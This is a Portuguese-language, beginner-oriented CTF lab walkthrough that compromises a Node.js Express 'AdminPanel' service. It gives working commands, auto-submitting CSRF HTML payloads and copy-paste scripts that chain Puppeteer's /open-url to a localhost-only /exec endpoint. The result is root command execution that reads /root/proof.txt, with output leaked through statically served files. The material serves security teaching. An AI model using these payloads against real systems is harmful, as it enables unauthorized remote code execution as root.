---
tags: [ctf, walkthrough, didatico, offsec, web, nodejs, express, puppeteer, csrf, command-injection, localhost-bypass]
alvo: 192.168.139.219
servico: Node.js Express AdminPanel (porta 3000)
vulnerabilidades: open-url arbitrario, CSRF contra localhost, command injection, static file exposure
nivel: iniciante
status: comprometido (root)
data: 2026-07-11
---

# Walkthrough Didático — AdminPanel CSRF para RCE como root

> **Objetivo deste documento:** conduzir uma pessoa iniciante, passo a passo, desde o primeiro contato com o alvo `192.168.139.219` até a leitura da proof de root.  
> Este não é um relatório executivo. É um material de estudo: cada fase explica **o que fazer**, **como o comando foi montado**, **o que observar**, **por que aquela decisão faz sentido** e **qual hipótese estamos testando**.

📂 **Exploit/payload e wordlists criados nesta exploração** estão em [`Artefatos/`](Artefatos/) (`csrf_payload_proof.html`, `csrf_payload_id.html`, `csrf_payload_user_check.html`).

Ao final, a cadeia explorada será:

```text
nmap na porta 3000
→ identificar aplicação Express
→ descobrir formulário que chama /open-url
→ testar /open-url
→ ler package.json e app.js expostos por express.static(__dirname)
→ entender que /exec executa comandos, mas só aceita localhost
→ perceber que /open-url usa Puppeteer/Chromium no próprio servidor
→ criar HTML CSRF com form POST para http://127.0.0.1:3000/exec
→ mandar /open-url abrir nosso HTML
→ /exec roda o comando como root
→ comando grava /root/proof.txt em arquivo dentro de /app
→ express.static expõe esse arquivo
→ ler proof via HTTP
```

Proof obtida:

```text
9f1e7852cc5424a602a2c0c926fcb94d
```

Observação importante: nesta instância não foi encontrada flag de usuário. A enumeração de `/home/ubuntu` mostrou apenas arquivos padrão (`.bashrc`, `.profile`, `.bash_logout`) e `authorized_keys` vazio. O único arquivo de flag/proof encontrado foi `/root/proof.txt`.

---

## Como usar este documento

Para cada fase você verá:

- **O que fazer** — comandos prontos para copiar e colar.
- **Como o comando foi montado** — explicação das flags e parâmetros.
- **Saída obtida / esperada** — o que deve aparecer se tudo estiver funcionando.
- **O que observar** — a parte da saída que importa para a tomada de decisão.
- **Por quê / Decisão** — o raciocínio humano que conecta um passo ao próximo.

O objetivo não é decorar comandos. O objetivo é entender o fluxo:

```text
observar → levantar hipótese → testar → interpretar saída → escolher o próximo passo
```

---

# Fase 0 — Preparação do ambiente

## O que fazer

Defina variáveis para o alvo:

```bash
TARGET=192.168.139.219
PORT=3000
BASE="http://$TARGET:$PORT"
```

Descubra seu IP de callback, isto é, o IP pelo qual o alvo consegue alcançar sua máquina atacante:

```bash
ATTACKER_IP=$(ip route get "$TARGET" | awk '{print $7; exit}')
echo "$ATTACKER_IP"
```

## Como o comando foi montado

| Parte | O que faz | Por que usamos |
|---|---|---|
| `TARGET=192.168.139.219` | Guarda o IP do alvo em uma variável | Evita digitar o IP várias vezes e errar |
| `PORT=3000` | Guarda a porta da aplicação | O enunciado informa que o serviço principal está nessa porta |
| `BASE="http://$TARGET:$PORT"` | Monta a URL base | Facilita os comandos com `curl` |
| `ip route get "$TARGET"` | Pergunta ao Linux qual rota será usada até o alvo | Descobre automaticamente a interface correta da VPN/lab |
| `awk '{print $7; exit}'` | Extrai o campo do IP de origem escolhido pelo kernel | Esse IP será usado pelo alvo para acessar nosso servidor HTTP |

## Saída obtida

No ambiente validado:

```text
192.168.45.205
```

## O que observar

Esse IP precisa ser alcançável pelo alvo. Em labs OffSec/PG, geralmente será algo como `192.168.45.x` na interface `tun0`.

Se o comando não retornar nada, cheque sua VPN:

```bash
ip addr
ip route
```

## Por quê / Decisão

Mais tarde vamos hospedar uma página HTML maliciosa na nossa máquina. O alvo precisa abrir essa página. Se usarmos o IP errado, o `/open-url` vai tentar abrir uma URL que não chega até nós, e a exploração falha antes de começar.

---

# Fase 1 — Reconhecimento inicial com Nmap

## O que fazer

Como o enunciado já nos aponta a porta `3000`, começamos por ela:

```bash
nmap -sV -p "$PORT" "$TARGET"
```

## Como o comando foi montado

| Parâmetro | O que faz | Por que usamos |
|---|---|---|
| `nmap` | Ferramenta de varredura de portas e serviços | Primeiro precisamos saber se há serviço respondendo |
| `-sV` | Tenta identificar versão/tecnologia do serviço | Ajuda a descobrir se é Apache, Express, Python, etc. |
| `-p "$PORT"` | Escaneia apenas a porta definida em `PORT` | O lab já indicou a porta, então economizamos tempo |
| `"$TARGET"` | IP do alvo | Host que estamos explorando |

## Saída obtida

```text
PORT     STATE SERVICE VERSION
3000/tcp open  http    Node.js Express framework
```

## O que observar

A informação importante é:

```text
Node.js Express framework
```

Isso nos diz que:

- estamos lidando com uma aplicação web;
- ela provavelmente usa rotas HTTP como `/alguma-coisa`;
- o backend é Node.js;
- arquivos como `app.js`, `server.js` e `package.json` podem existir;
- erros de configuração comuns em Express podem expor arquivos estáticos.

## Por quê / Decisão

Quando vemos uma aplicação Express, uma boa sequência humana é:

1. abrir a raiz `/`;
2. olhar HTML e JavaScript;
3. procurar endpoints;
4. testar endpoints manualmente;
5. tentar ler arquivos típicos de projeto Node (`package.json`, `app.js`, `server.js`).

Esse raciocínio vale para muitos CTFs.

---

# Fase 2 — Abrir a página inicial e entender a interface

## O que fazer

Use `curl` para ver o HTML da raiz:

```bash
curl -i --max-time 10 "$BASE/"
```

## Como o comando foi montado

| Parte | O que faz |
|---|---|
| `curl` | Faz requisições HTTP pelo terminal |
| `-i` | Mostra headers HTTP junto com o corpo |
| `--max-time 10` | Evita ficar travado se o servidor não responder |
| `"$BASE/"` | URL da aplicação |

## Saída obtida

Trecho relevante dos headers:

```http
HTTP/1.1 200 OK
X-Powered-By: Express
Content-Type: text/html; charset=utf-8
```

Trecho relevante do HTML:

```html
<h2>Query website</h2>
<form id="urlForm">
    <input type="text" id="urlInput" placeholder="https://example.com" required>
    <button type="submit">Query</button>
    <pre id="urlResult"></pre>
</form>
```

E o JavaScript:

```javascript
const res = await fetch('/open-url', {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({ url })
});
```

## O que observar

O formulário não envia para um site externo diretamente no navegador do usuário. Ele manda uma requisição para o backend:

```text
POST /open-url
Content-Type: application/json
{"url":"..."}
```

Isso é uma pista forte. O endpoint se chama `/open-url`, e o campo se chama `url`.

## Por quê / Decisão

Quando uma aplicação aceita uma URL fornecida pelo usuário, existem algumas classes de risco:

| Risco | Ideia simples |
|---|---|
| SSRF | O servidor acessa uma URL escolhida por nós |
| Open redirect | A aplicação redireciona para uma URL escolhida por nós |
| Browser pivot | O servidor abre a URL em um navegador automatizado |
| CSRF encadeado | Se esse navegador acessar nossa página, ela pode atacar serviços internos/localhost |

Ainda não sabemos qual é o caso, então precisamos testar `/open-url`.

---

# Fase 3 — Testar o endpoint `/open-url`

## O que fazer

Primeiro, confirme que `/open-url` não é uma rota GET comum:

```bash
curl -i --max-time 10 "$BASE/open-url"
```

## Saída esperada

```http
HTTP/1.1 404 Not Found
Cannot GET /open-url
```

Isso não é falha. É esperado, porque o JavaScript da página usava `POST`.

Agora teste com POST JSON:

```bash
curl -i --max-time 20 \
  -H 'Content-Type: application/json' \
  -d "{\"url\":\"$BASE/\"}" \
  "$BASE/open-url"
```

## Como o comando foi montado

| Parte | O que faz | Por que usamos |
|---|---|---|
| `-i` | Mostra status e headers | Ajuda a confirmar HTTP 200/400/500 |
| `--max-time 20` | Dá tempo para o backend abrir a URL | Puppeteer/navegador pode demorar alguns segundos |
| `-H 'Content-Type: application/json'` | Informa que o corpo é JSON | O frontend original usa esse header |
| `-d "{\"url\":\"$BASE/\"}"` | Envia o JSON esperado pelo endpoint | Estamos simulando o formulário da página |
| `"$BASE/open-url"` | Endpoint descoberto no JavaScript | Rota que processa a URL |

## Saída obtida

```json
{"message":"Opened URL: http://192.168.139.219:3000/"}
```

## O que observar

A resposta diz:

```text
Opened URL
```

Isso confirma que o backend realmente tenta abrir a URL que fornecemos.

## Por quê / Decisão

Agora temos uma funcionalidade interessante, mas ainda não sabemos como ela abre a URL.

Pergunta humana:

```text
O backend apenas faz request HTTP simples ou abre um navegador real?
```

Essa diferença importa:

- se for request simples (`axios`, `fetch`, `http.get`), talvez seja SSRF clássico;
- se for navegador real (`Puppeteer`, `Playwright`, Selenium), conseguimos entregar HTML/JavaScript que será interpretado pelo navegador do servidor.

Para responder isso, precisamos ver o código da aplicação.

---

# Fase 4 — Procurar arquivos de projeto expostos

## O que fazer

Em aplicações Node/Express, teste arquivos comuns:

```bash
curl -s "$BASE/package.json"
```

```bash
curl -s "$BASE/app.js"
```

Também vale testar, se necessário:

```bash
curl -s "$BASE/server.js"
curl -s "$BASE/index.js"
```

## Como os comandos foram montados

| Parte | O que faz |
|---|---|
| `curl -s` | Faz a requisição em modo silencioso, sem barra de progresso |
| `package.json` | Arquivo padrão de projetos Node.js, lista dependências |
| `app.js` | Nome comum para o arquivo principal de uma aplicação Express |
| `server.js` / `index.js` | Outros nomes comuns de entrada em apps Node |

## Saída obtida — `package.json`

```json
{
  "dependencies": {
    "body-parser": "^2.2.0",
    "express": "^5.1.0",
    "puppeteer": "^24.9.0"
  }
}
```

## O que observar

Três dependências importam:

| Dependência | Por que importa |
|---|---|
| `express` | Confirma framework web |
| `body-parser` | Indica que a aplicação aceita dados no corpo de requisições POST |
| `puppeteer` | Indica automação de navegador Chromium |

`puppeteer` é a pista principal. Ele sugere que `/open-url` provavelmente abre a URL usando um navegador no servidor.

## Saída obtida — `app.js`

Trecho inicial:

```javascript
const express = require('express');
const bodyParser = require('body-parser');
const puppeteer = require('puppeteer');
const { exec } = require('child_process');
const path = require('path');
```

Trecho de configuração:

```javascript
app.use(bodyParser.json());
app.use(bodyParser.urlencoded({ extended: true }));
app.use(express.static(path.join(__dirname, './')));
```

## O que observar

Essa linha é crítica:

```javascript
app.use(express.static(path.join(__dirname, './')));
```

Explicação simples:

- `__dirname` é o diretório onde está o arquivo `app.js`;
- `express.static(...)` serve arquivos desse diretório via HTTP;
- como o desenvolvedor apontou para `./`, a aplicação está servindo o diretório inteiro.

Foi por isso que conseguimos acessar:

```text
/package.json
/app.js
```

## Por quê / Decisão

Agora já temos uma falha de exposição de código. Isso muda totalmente a exploração:

Antes:

```text
Estamos adivinhando o comportamento da aplicação.
```

Agora:

```text
Podemos ler o código e explorar com precisão.
```

O próximo passo é analisar as rotas vulneráveis.

---

# Fase 5 — Entender `/open-url` no código

## O que fazer

Leia o trecho da rota:

```bash
curl -s "$BASE/app.js" | sed -n '/app.post('\\''\\/open-url'\\''/,/});/p'
```

Se o comando acima ficar confuso por causa das aspas, use a forma simples:

```bash
curl -s "$BASE/app.js" | sed -n '12,32p'
```

## Saída obtida

```javascript
app.post('/open-url', async (req, res) => {
    const { url } = req.body;

    if (!url || !/^https?:\/\//.test(url)) {
        return res.status(400).json({ error: 'Invalid or missing URL' });
    }

    try {
        const browser = await puppeteer.launch({
            executablePath: '/usr/bin/chromium-browser',
            args: [ '--disable-gpu', '--disable-setuid-sandbox', '--no-sandbox', '--no-zygote' ]
        })
        const page = await browser.newPage();
        await page.goto(url);
        await browser.close();
        res.json({ message: `Opened URL: ${url}` });
    } catch (error) {
        res.status(500).json({ error: error.message || 'Failed to open URL' });
    }
});
```

## O que observar

Pontos importantes:

| Código | Significado |
|---|---|
| `const { url } = req.body` | A URL vem do usuário |
| `/^https?:\/\//` | Só aceita URL começando com `http://` ou `https://` |
| `puppeteer.launch(...)` | Abre um navegador Chromium |
| `page.goto(url)` | O navegador visita a URL escolhida por nós |
| `--no-sandbox` | Chromium roda sem sandbox, típico de CTF/containers |

## Conceito: por que Puppeteer muda o ataque?

Se o servidor usasse um cliente HTTP simples, ele apenas baixaria o conteúdo da URL.

Com Puppeteer, o servidor abre a URL como se fosse um navegador:

- interpreta HTML;
- cria DOM;
- executa JavaScript;
- envia formulários;
- carrega iframes;
- faz requisições para `127.0.0.1` a partir da máquina do servidor.

Isso permite um ataque conhecido como **browser pivot**:

```text
Nós controlamos uma página externa.
O navegador do servidor abre essa página.
Essa página faz o navegador do servidor atacar algo interno/local.
```

## Por quê / Decisão

Agora temos metade da cadeia:

```text
Nós conseguimos fazer o servidor abrir uma página nossa.
```

Precisamos descobrir o que existe no servidor que só é acessível localmente. O código mostra exatamente isso: a rota `/exec`.

---

# Fase 6 — Entender `/exec` no código

## O que fazer

Leia o trecho da rota `/exec`:

```bash
curl -s "$BASE/app.js" | sed -n '34,70p'
```

## Saída obtida

```javascript
app.post('/exec', (req, res) => {
    const clientIP = req.connection.remoteAddress;

    if (clientIP !== '::1' && clientIP !== '127.0.0.1' && clientIP !== '::ffff:127.0.0.1') {
        return res.status(403).json({ error: 'Access denied' });
    }

    const { command } = req.body;

    if (!command) {
        return res.status(400).json({ error: 'Missing command' });
    }

    exec(command, (error, stdout, stderr) => {
        if (error) {
            return res.status(500).json({ error: stderr || error.message });
        }

        res.json({ output: stdout });
    });
});
```

## O que observar

Há três informações críticas:

### 1. Restrição por IP de origem

```javascript
if (clientIP !== '::1' && clientIP !== '127.0.0.1' && clientIP !== '::ffff:127.0.0.1') {
    return res.status(403).json({ error: 'Access denied' });
}
```

A rota bloqueia qualquer cliente que não venha de localhost.

### 2. O comando vem do usuário

```javascript
const { command } = req.body;
```

O parâmetro `command` vem do corpo do POST.

### 3. O comando é executado no shell

```javascript
exec(command, ...)
```

`exec` do Node.js chama o shell do sistema. Isso é command injection direto.

## Conceito: command injection

Command injection acontece quando dados controlados pelo usuário chegam a uma função que executa comandos do sistema.

Exemplo conceitual:

```javascript
exec(req.body.command)
```

Se o usuário manda:

```text
id
```

O sistema executa:

```bash
id
```

Se manda:

```text
cat /etc/passwd
```

O sistema executa:

```bash
cat /etc/passwd
```

Isso é crítico porque transforma uma rota HTTP em terminal remoto.

## Por quê / Decisão

O caminho de exploração está claro:

```text
Nosso IP externo → /exec = bloqueado
127.0.0.1 → /exec = permitido
Puppeteer roda no servidor → consegue acessar 127.0.0.1
```

Então vamos fazer o Puppeteer enviar uma requisição para `/exec`.

---

# Fase 7 — Confirmar que `/exec` bloqueia nosso IP

## O que fazer

Teste `/exec` diretamente do atacante:

```bash
curl -i --max-time 10 \
  -d 'command=id' \
  "$BASE/exec"
```

## Como o comando foi montado

| Parte | O que faz |
|---|---|
| `-d 'command=id'` | Envia um POST form-urlencoded com o campo `command` |
| `command=id` | Pede para executar o comando `id` |
| `$BASE/exec` | Rota vulnerável, mas restrita a localhost |

## Saída esperada

```http
HTTP/1.1 403 Forbidden
```

```json
{"error":"Access denied"}
```

## O que observar

O bloqueio é esperado. Ele confirma que:

- `/exec` existe;
- o backend processou a requisição;
- a proteção por IP está ativa;
- precisamos fazer a requisição parecer vir de localhost.

## Por quê / Decisão

Esse teste evita uma confusão comum:

```text
Tentei /exec e deu 403, então não é explorável.
```

Na verdade, o `403` é parte da vulnerabilidade. Ele nos diz que existe uma API poderosa protegida apenas por confiança em `127.0.0.1`.

Essa confiança será quebrada usando o Puppeteer.

---

# Fase 8 — Entender a estratégia CSRF

## Conceito: CSRF

CSRF significa **Cross-Site Request Forgery**.

Em termos simples:

```text
Uma vítima autenticada ou privilegiada visita uma página controlada pelo atacante.
Essa página força o navegador da vítima a enviar uma requisição para outro sistema.
O outro sistema aceita a requisição porque ela veio do navegador da vítima.
```

Neste lab, a "vítima" não é um usuário humano. A vítima é o Chromium controlado pelo Puppeteer no servidor.

O fluxo fica:

```text
Atacante hospeda HTML
→ /open-url manda o Chromium do servidor abrir esse HTML
→ HTML envia form POST para http://127.0.0.1:3000/exec
→ /exec vê origem 127.0.0.1 e permite
→ command é executado
```

## Por que usar formulário HTML e não `fetch`?

Poderíamos pensar em usar:

```javascript
fetch("http://127.0.0.1:3000/exec", {
  method: "POST",
  headers: {"Content-Type": "application/json"},
  body: JSON.stringify({command: "id"})
})
```

Mas isso pode gerar problemas de CORS e preflight (`OPTIONS`), porque é uma requisição cross-origin com JSON.

Um formulário HTML simples:

```html
<form method="POST" action="http://127.0.0.1:3000/exec">
```

envia por padrão:

```text
Content-Type: application/x-www-form-urlencoded
```

E a aplicação aceita esse formato porque tem:

```javascript
app.use(bodyParser.urlencoded({ extended: true }));
```

Decisão: vamos usar formulário. É mais simples e mais confiável.

---

# Fase 9 — Criar o payload CSRF

## O que fazer

Crie uma pasta temporária para servir o HTML:

```bash
rm -rf /tmp/adminpanel-csrf
mkdir -p /tmp/adminpanel-csrf
```

Crie o payload:

```bash
cat > /tmp/adminpanel-csrf/index.html <<'EOF'
<!doctype html>
<html>
<body>
<form id="csrf" action="http://127.0.0.1:3000/exec" method="POST" target="sink">
  <input type="hidden" name="command" value="cat /root/proof.txt > proof.txt 2>&1">
</form>
<iframe name="sink" style="display:none"></iframe>
<script>
  document.getElementById('csrf').submit();
</script>
</body>
</html>
EOF
```

## Como o payload foi montado

| Parte | O que faz |
|---|---|
| `<form ... action="http://127.0.0.1:3000/exec">` | Envia o POST para a API local do servidor |
| `method="POST"` | Usa o método esperado pela rota `/exec` |
| `target="sink"` | Envia a resposta para um iframe escondido, evitando navegação visível |
| `<input type="hidden" name="command" ...>` | Cria o campo `command` esperado pelo backend |
| `cat /root/proof.txt > proof.txt 2>&1` | Lê a proof de root e grava no arquivo `proof.txt` dentro do diretório atual da aplicação |
| `document.getElementById('csrf').submit();` | Envia o formulário automaticamente assim que a página carrega |

## Por que gravar em `proof.txt`?

O endpoint `/exec` retorna JSON com `stdout`, mas esse retorno vai para o navegador Puppeteer, não diretamente para nós.

Então precisamos de um canal de saída.

O código já nos deu esse canal:

```javascript
app.use(express.static(path.join(__dirname, './')));
```

Como a aplicação serve o diretório `/app` estaticamente, se o comando gravar um arquivo em `/app/proof.txt`, poderemos ler:

```text
http://192.168.139.219:3000/proof.txt
```

Essa é a parte mais importante da cadeia:

```text
RCE sem canal de saída direto
→ gravar output em arquivo
→ ler arquivo pela falha de static file exposure
```

## O que observar

O comando escolhido é propositalmente simples e validável:

```bash
cat /root/proof.txt > proof.txt 2>&1
```

Ele não tenta shell reversa, não altera usuário, não persiste acesso. Só lê a proof e grava em arquivo.

Para CTF, isso é suficiente.

---

# Fase 10 — Servir o payload HTML

## O que fazer

Em um terminal, rode:

```bash
cd /tmp/adminpanel-csrf
python3 -m http.server 8002 --bind 0.0.0.0
```

Deixe esse terminal aberto.

## Como o comando foi montado

| Parte | O que faz |
|---|---|
| `cd /tmp/adminpanel-csrf` | Entra na pasta onde está o `index.html` |
| `python3 -m http.server 8002` | Sobe um servidor HTTP simples na porta `8002` |
| `--bind 0.0.0.0` | Escuta em todas as interfaces, incluindo a interface da VPN |

## O que observar

O terminal deve mostrar algo como:

```text
Serving HTTP on 0.0.0.0 port 8002
```

Se aparecer:

```text
Address already in use
```

use outra porta:

```bash
python3 -m http.server 8003 --bind 0.0.0.0
```

Nesse caso, lembre de trocar `8002` por `8003` nos comandos seguintes.

## Teste local

Em outro terminal:

```bash
curl -s "http://$ATTACKER_IP:8002/" | head
```

Você deve ver:

```html
<!doctype html>
<html>
<body>
<form id="csrf" action="http://127.0.0.1:3000/exec" method="POST" target="sink">
```

## Por quê / Decisão

Antes de mandar o alvo abrir nossa página, confirmamos que ela está acessível. Isso evita perder tempo com um erro simples: servidor local parado, porta errada ou IP errado.

---

# Fase 11 — Disparar o CSRF via `/open-url`

## O que fazer

Em outro terminal, rode:

```bash
curl -s --max-time 20 \
  -H 'Content-Type: application/json' \
  -d "{\"url\":\"http://$ATTACKER_IP:8002/\"}" \
  "$BASE/open-url"
```

## Como o comando foi montado

| Parte | O que faz |
|---|---|
| `curl -s` | Faz a requisição sem barra de progresso |
| `--max-time 20` | Dá tempo para o Puppeteer abrir a URL |
| `-H 'Content-Type: application/json'` | Envia o formato esperado por `/open-url` |
| `-d "{\"url\":\"http://$ATTACKER_IP:8002/\"}"` | Manda o servidor abrir nossa página |
| `"$BASE/open-url"` | Endpoint que controla o Puppeteer |

## Saída obtida

```json
{"message":"Opened URL: http://192.168.45.205:8002/"}
```

No terminal do servidor Python, deve aparecer:

```text
192.168.139.219 - - "GET / HTTP/1.1" 200 -
```

## O que observar

O `GET /` vindo de `192.168.139.219` é a evidência de que:

```text
o alvo realmente buscou nossa página
```

Se esse GET apareceu, então:

1. `/open-url` aceitou nossa URL;
2. Puppeteer abriu o Chromium;
3. Chromium acessou nosso servidor HTTP;
4. nosso HTML carregou;
5. o JavaScript enviou o formulário;
6. `/exec` recebeu POST vindo de `127.0.0.1`.

## Por quê / Decisão

Depois desse ponto, não esperamos ver a saída do comando diretamente no terminal. O comando gravou a proof em `proof.txt` dentro da aplicação. Então o próximo passo é buscar esse arquivo via HTTP.

---

# Fase 12 — Ler a proof gravada pela execução remota

## O que fazer

```bash
curl -s "$BASE/proof.txt"
```

## Saída obtida

```text
9f1e7852cc5424a602a2c0c926fcb94d
```

## O que observar

Essa saída confirma três coisas ao mesmo tempo:

| Evidência | O que prova |
|---|---|
| O arquivo `proof.txt` apareceu via HTTP | Conseguimos escrever no diretório servido pela aplicação |
| O conteúdo é o hash da proof | O comando `cat /root/proof.txt` rodou |
| A proof veio de `/root` | A execução aconteceu com privilégio suficiente para ler arquivo de root |

## Decisão

A máquina está comprometida para o objetivo do lab. A proof final é:

```text
9f1e7852cc5424a602a2c0c926fcb94d
```

---

# Fase 13 — Confirmar o usuário de execução

## Por que fazer isso?

Já lemos `/root/proof.txt`, então sabemos que há privilégio alto. Mesmo assim, em um estudo didático é útil confirmar o contexto de execução com `id`.

## O que fazer

Troque o payload para executar `id`:

```bash
cat > /tmp/adminpanel-csrf/index.html <<'EOF'
<!doctype html>
<html>
<body>
<form id="csrf" action="http://127.0.0.1:3000/exec" method="POST" target="sink">
  <input type="hidden" name="command" value="id > id.txt 2>&1">
</form>
<iframe name="sink" style="display:none"></iframe>
<script>
  document.getElementById('csrf').submit();
</script>
</body>
</html>
EOF
```

Dispare de novo:

```bash
curl -s --max-time 20 \
  -H 'Content-Type: application/json' \
  -d "{\"url\":\"http://$ATTACKER_IP:8002/\"}" \
  "$BASE/open-url"
```

Leia o resultado:

```bash
curl -s "$BASE/id.txt"
```

## Saída obtida

```text
uid=0(root) gid=0(root) groups=0(root)
```

## O que observar

`uid=0(root)` significa que o processo Node/Express está rodando como root.

## Por quê / Decisão

Essa é uma má prática grave: uma aplicação web exposta não deveria rodar como root. Se uma rota tem command injection e o processo roda como root, a command injection já nasce com privilégio máximo.

---

# Fase 14 — Verificar se existe flag de usuário

## Por que verificar?

Em labs OffSec/PG, é comum existirem:

```text
/home/<usuario>/local.txt
/root/proof.txt
```

Neste alvo, a proof de root existe, mas precisamos confirmar se há alguma user flag antes de concluir.

## O que fazer

Troque o payload para enumerar `/home` e procurar nomes comuns de flag:

```bash
cat > /tmp/adminpanel-csrf/index.html <<'EOF'
<!doctype html>
<html>
<body>
<form id="csrf" action="http://127.0.0.1:3000/exec" method="POST" target="sink">
  <input type="hidden" name="command" value="(echo '--- /home ---'; find /home -maxdepth 6 -printf '%M %u %g %s %p\n' 2>/dev/null; echo '--- named flags ---'; find /home /root /app -type f \( -iname 'local.txt' -o -iname 'user.txt' -o -iname 'root.txt' -o -iname 'proof.txt' -o -iname 'flag.txt' \) 2>/dev/null) > user_check.txt 2>&1">
</form>
<iframe name="sink" style="display:none"></iframe>
<script>
  document.getElementById('csrf').submit();
</script>
</body>
</html>
EOF
```

Dispare:

```bash
curl -s --max-time 20 \
  -H 'Content-Type: application/json' \
  -d "{\"url\":\"http://$ATTACKER_IP:8002/\"}" \
  "$BASE/open-url"
```

Leia:

```bash
curl -s "$BASE/user_check.txt"
```

## Saída obtida

```text
--- /home ---
drwxr-x--- ubuntu ubuntu 4096 /home/ubuntu
-rw-r--r-- ubuntu ubuntu 220 /home/ubuntu/.bash_logout
drwx------ ubuntu ubuntu 4096 /home/ubuntu/.ssh
-rw------- ubuntu ubuntu 0 /home/ubuntu/.ssh/authorized_keys
-rw-r--r-- ubuntu ubuntu 3771 /home/ubuntu/.bashrc
-rw-r--r-- ubuntu ubuntu 807 /home/ubuntu/.profile
--- named flags ---
/root/proof.txt
```

## O que observar

O usuário existente é:

```text
ubuntu
```

Mas dentro de `/home/ubuntu` só existem arquivos padrão:

```text
.bash_logout
.bashrc
.profile
.ssh/authorized_keys
```

E o único arquivo de flag/proof encontrado pelos nomes comuns foi:

```text
/root/proof.txt
```

## Decisão

Conclusão operacional:

```text
Não há user flag/local.txt visível nesta instância.
A flag/proof válida do lab é /root/proof.txt.
```

---

# Sequência direta — copiar e colar

Esta seção é para reproduzir a exploração completa com o mínimo de passos. Use dois terminais.

## Terminal 1 — servidor HTTP do payload

```bash
TARGET=192.168.139.219
PORT=3000
BASE="http://$TARGET:$PORT"
ATTACKER_IP=$(ip route get "$TARGET" | awk '{print $7; exit}')

rm -rf /tmp/adminpanel-csrf
mkdir -p /tmp/adminpanel-csrf

cat > /tmp/adminpanel-csrf/index.html <<'EOF'
<!doctype html>
<html>
<body>
<form id="csrf" action="http://127.0.0.1:3000/exec" method="POST" target="sink">
  <input type="hidden" name="command" value="cat /root/proof.txt > proof.txt 2>&1">
</form>
<iframe name="sink" style="display:none"></iframe>
<script>
  document.getElementById('csrf').submit();
</script>
</body>
</html>
EOF

cd /tmp/adminpanel-csrf
python3 -m http.server 8002 --bind 0.0.0.0
```

Deixe esse terminal aberto.

## Terminal 2 — disparo e leitura

```bash
TARGET=192.168.139.219
PORT=3000
BASE="http://$TARGET:$PORT"
ATTACKER_IP=$(ip route get "$TARGET" | awk '{print $7; exit}')

echo "[*] Meu IP para callback: $ATTACKER_IP"
echo "[*] Reconhecimento rápido"
nmap -sV -p "$PORT" "$TARGET"

echo "[*] Confirmando exposição do código"
curl -s "$BASE/package.json"
curl -s "$BASE/app.js" | sed -n '1,80p'

echo "[*] Disparando CSRF via /open-url"
curl -s --max-time 20 \
  -H 'Content-Type: application/json' \
  -d "{\"url\":\"http://$ATTACKER_IP:8002/\"}" \
  "$BASE/open-url"

echo
echo "[*] Aguardando criação do arquivo"
sleep 2

echo "[*] Lendo proof"
curl -s "$BASE/proof.txt"
echo
```

Resultado esperado:

```text
9f1e7852cc5424a602a2c0c926fcb94d
```

---

# Cadeia de exploração — resumo visual

```text
Preparação
   └─ descobrir ATTACKER_IP com ip route get

Reconhecimento
   └─ nmap -sV -p3000
       └─ Node.js Express framework

Enumeração web
   └─ GET /
       └─ formulário chama POST /open-url com JSON {url}

Teste funcional
   └─ POST /open-url {"url":"http://alvo:3000/"}
       └─ resposta "Opened URL"

Exposição de código
   ├─ GET /package.json
   │   └─ express + body-parser + puppeteer
   └─ GET /app.js
       ├─ express.static(__dirname)
       ├─ /open-url abre URL com Puppeteer
       └─ /exec executa command, mas só aceita localhost

Validação da proteção
   └─ POST /exec command=id
       └─ 403 Access denied vindo do nosso IP

Bypass humano da restrição
   └─ hospedar HTML com form POST para http://127.0.0.1:3000/exec
       └─ /open-url faz o Chromium do servidor abrir o HTML
           └─ Chromium envia POST local para /exec
               └─ /exec executa como root
                   └─ grava /root/proof.txt em /app/proof.txt
                       └─ express.static permite ler /proof.txt

Resultado
   └─ 9f1e7852cc5424a602a2c0c926fcb94d
```

---

# Conceitos para revisar

| Conceito | Explicação simples |
|---|---|
| **Express** | Framework web para Node.js. Define rotas como `GET /`, `POST /open-url`, `POST /exec`. |
| **Rota HTTP** | Um caminho da aplicação que responde a um método específico, por exemplo `POST /exec`. |
| **Body parser** | Middleware que lê o corpo da requisição e transforma em `req.body`. Sem ele, o backend não entenderia `command=id`. |
| **Puppeteer** | Biblioteca Node.js que controla um navegador Chromium. Se o servidor usa Puppeteer para abrir URLs externas, uma página do atacante pode executar no navegador do servidor. |
| **SSRF** | Falha em que o servidor acessa uma URL escolhida pelo atacante. Aqui é uma variação com navegador, mais poderosa que SSRF simples. |
| **Browser pivot** | Uso de um navegador controlado pelo servidor para alcançar recursos internos, como `127.0.0.1`. |
| **CSRF** | Técnica em que uma página força o navegador da vítima a enviar uma requisição para outro endpoint. Aqui a "vítima" é o Chromium do servidor. |
| **Localhost trust** | Antipadrão de segurança em que uma API confia em requisições vindas de `127.0.0.1`. Isso falha se um navegador/serviço interno puder ser induzido a chamar a API. |
| **Command injection** | Entrada controlada pelo usuário chega a uma função que executa comandos do sistema, como `exec(command)`. |
| **Static file exposure** | Configuração que expõe arquivos locais via HTTP. Aqui, `express.static(__dirname)` expôs `app.js`, `package.json` e arquivos criados por comandos. |
| **Canal de saída** | Forma de recuperar resultado de um comando executado remotamente. Aqui usamos arquivo estático (`proof.txt`) como canal de saída. |
| **Preflight CORS** | Requisição `OPTIONS` enviada por navegadores antes de certos requests cross-origin. Evitamos isso usando formulário HTML simples em vez de `fetch` JSON. |

---

# Erros comuns de iniciante e como evitar

| Erro | Por que acontece | Como evitar |
|---|---|---|
| Tentar acessar `/open-url` com GET e concluir que não existe | O frontend usa POST, não GET | Leia o JavaScript da página e replique o método correto |
| Tentar `/exec` direto e desistir após `403` | Não perceber que o bloqueio por IP é parte da cadeia | Use o `403` como pista: a rota existe, só precisa vir de localhost |
| Usar `fetch` JSON no payload e enfrentar CORS | JSON cross-origin pode gerar preflight | Use formulário HTML `application/x-www-form-urlencoded` |
| Usar `127.0.0.1` como URL no `/open-url` para servir seu payload | Para o alvo, `127.0.0.1` é ele mesmo, não sua máquina | Use `ATTACKER_IP` descoberto com `ip route get` |
| Subir `python3 -m http.server` na interface errada | Bind padrão pode não aceitar conexão pela VPN em alguns ambientes | Use `--bind 0.0.0.0` |
| Esperar que o output de `/exec` volte no seu terminal | A resposta vai para o Chromium/Puppeteer, não para você | Redirecione a saída do comando para arquivo dentro de `/app` |
| Esquecer de olhar o terminal do servidor Python | O GET do alvo é evidência essencial | Confirme a linha `192.168.139.219 - - "GET /"` |
| Procurar `local.txt` sem verificar `/home` | Nem toda máquina tem user flag | Enumere `/home` e procure nomes comuns |
